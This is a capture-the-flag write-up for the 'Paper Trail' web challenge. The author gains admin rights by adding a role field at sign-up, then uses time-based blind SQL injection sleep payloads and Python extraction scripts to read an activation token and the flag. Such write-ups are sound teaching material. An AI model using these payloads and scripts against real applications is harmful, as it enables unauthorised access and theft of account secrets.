# BYPASS CTF 2026-27 Quals - [Web] Paper Trail

| Category | Points | Solved |
|---|---|---|
| Web | 250 | 2026-12-26 16:21 KST |

### Description

> Vantage Markets is a small paper-trading demo -- sign up, buy and sell. Everything you can do in the UI, you can also do with a slightly different request.
>
> Somewhere past the login wall is a settings page that isn't meant for people like you.

<br>

### Analysis

`/settings.html` opens even without logging in, and its source shows that if the role is `admin`, it calls `/api/admin/flag` and displays the result.

I logged in with a normal account and requested it directly, and got a 403.

The sign-up request from the page sends only username, email and password. I added one more field, `"role":"admin"`.

```text
POST /api/register
{"username":"l2b18011","email":"l2b18011@example.com","password":"<password>","role":"admin"}
```

![Signing up with role=admin](img/11.png)

It answered `Admin accounts require activation before first use.`, and logging in was blocked with `account not active`.

The script on the first page sends `probe: '1=1'` to `/api/activation-probe` when the account is inactive.

It looked like an SQL condition, so I put in `sleep(1.5)`: the body was the same and only the response came later. `pg_sleep` caused no delay, so it is probably in the MySQL family.

```text
POST /api/activation-probe
{"username":"lanc26582","probe":"1=(select 1 from (select sleep(1.5)) t)"}
```

![Response to a probe of 1=1](img/12.png)

![Response to a probe with sleep](img/13.png)

<br>

### Rabbit Hole

I tried adding activation fields at sign-up and changing the form of role.

```text
POST /api/register
{"username":"l2c23689","email":"l2c23689@example.com","password":"<password>","role":"admin","active":true,"is_active":true,"isActive":true,"activated":true,"status":"active"}
{"username":"l2d9228","email":"l2d9228@example.com","password":"<password>","role":"ADMIN"}
{"username":"l2e26391","email":"l2e26391@example.com","password":"<password>","role":["admin"]}
```

The account with the extra fields was still `account not active`, and `ADMIN` and `["admin"]` just became `user`.

With the probe, I split the delay into 4 levels to read 2 bits at a time, and it came out as 67 tables.

```sql
1=(select 1 from (select sleep(0.5*((ifnull((select count(*) from information_schema.tables where table_schema=database()),0)>>6)&3))) t)
```

The response for `>>6` took 0.85 seconds, so I read it as 1, but the server was simply slow. When I sent it again later, it took 0.46 seconds.

<br>

### Exploit

I thought there might be a separate activation path, so I checked a few and found `/api/activate`, which does not appear on the page.

It asks for a username and a token. Where am I supposed to get the token..

![What activate asks for](img/14.png)

I switched to asking only true or false, one bit at a time. A fast response means false, and a slow one is asked once more. `S` is the delay in seconds.

```python
S, BUDGET, T0 = 1.0, 62, time.time()
# ...
def send(probe):
    global conn
    if time.time() - T0 > BUDGET: raise Out
    body = json.dumps({'username': U, 'probe': probe})
    for a in range(2):
        if conn is None:
            conn = http.client.HTTPSConnection(HOST, PORT, timeout=8, context=ctx); conn.connect()
        t = time.perf_counter()
        try:
            conn.request('POST', '/api/activation-probe', body, {'Content-Type': 'application/json'})
            r = conn.getresponse(); d = r.read(); break
        except (http.client.RemoteDisconnected, ConnectionResetError, BrokenPipeError):
            conn = None
            if a: raise
    dt = time.perf_counter() - t
    # ...
    return dt
# ...
def ask(c):
    if c in cache: return cache[c]
    p = f'1=(select 1 from (select sleep(if(({c}),{S},0))) t)'
    dt = send(p)
    # a reply faster than S proves false; a slow one may be server lag, so true needs two slow replies
    v = dt >= S + 0.15 and send(p) >= S + 0.15
    cache[c] = v; json.dump(cache, open(CP, 'w'))
    return v
# ...
def num(e, bits):
    return sum(1 << i for i in range(bits) if ask(f'(({e})>>{i})&1'))
# ...
def text(e):
    n = num(f'select ifnull(length(({e})),0)', 7); s = ''
    print('  len', n, flush=True)
    try:
        for i in range(1, n + 1):
            s += chr(num(f'select ascii(substr(({e}),{i},1))', 7))
    finally:
        print('  so far:', repr(s), flush=True)
    return s
```

There were 3 tables, `positions`, `stocks` and `users`, and `users` has an `activation_token` column.

I read the 32-character token of the admin account I had made 8 characters at a time, compared each chunk with `=`, and read it again if it was wrong. `x` is the script above.

```python
M = "from users where username='l2b18011'"
# ...
s = 0.7
def bit(c, sure):
    p = f'1=(select 1 from (select sleep(if(({c}),{s},0))) t)'
    v = x.send(p) >= s + 0.1
    return (v and x.send(p) >= s + 0.1) if sure else v
try:
    for b in range(0, 32, 8):
        for tr in range(3):
            if str(b) in parts: break
            w = ''
            for i in range(b + 1, b + 9):
                e = f'select conv(substr(activation_token,{i},1),16,10) {M}'
                w += '%x' % sum(1 << k for k in range(4) if bit(f'(({e})>>{k})&1', tr > 0))
            ok = bit(f"(select substr(activation_token,{b+1},8) {M})='{w}'", True)
            # ...
            if ok: parts[str(b)] = w; json.dump(parts, open(P, 'w'))
except x.Out:
    print('budget reached, rerun')
```

Chunks kept coming out wrong along the way. A fast response is certainly 0, so I changed it to ask again only about the bits read as 1.

```python
q = lambda c: x.send(f'1=(select 1 from (select sleep(if(({c}),{s},0))) t)') >= s + 0.1
def bit(i, k): return q(f'((select conv(substr(activation_token,{i},1),16,10) {M})>>{k})&1')
try:
    for b in range(0, 32, 8):
        for tr in range(3):
            if str(b) in parts: break
            w = bits.setdefault(str(b), [])
            for j in range(8):
                i = b + 1 + j
                if len(w) <= j: w.append('%x' % sum(1 << k for k in range(4) if bit(i, k)))
                elif w[0] != '' and not (tr == 0 and b != 8):
                    v = int(w[j], 16); w[j] = '%x' % sum(1 << k for k in range(4) if v >> k & 1 and bit(i, k))
            # ...
            t = ''.join(w); c = f"(select substr(activation_token,{b+1},8) {M})='{t}'"
            ok = q(c) and q(c)
            # ...
            if ok: parts[str(b)] = t; json.dump(parts, open(P, 'w'))
except x.Out:
    print('budget reached, rerun', bits)
```

I sent the token to `/api/activate` and logged in, and the role was `admin`.

```text
POST /api/activate
{"username":"l2b18011","token":"<token>"}

POST /api/login
{"username":"l2b18011","password":"<password>"}

GET /api/me
GET /api/admin/flag
```

![Response with the flag](img/15.png)

The same name cannot sign up twice, so the sign-up in the figure was sent with a new account, `l2h22207`.

flag is

***bypass{f5b39799929fb13f268d5c13}***
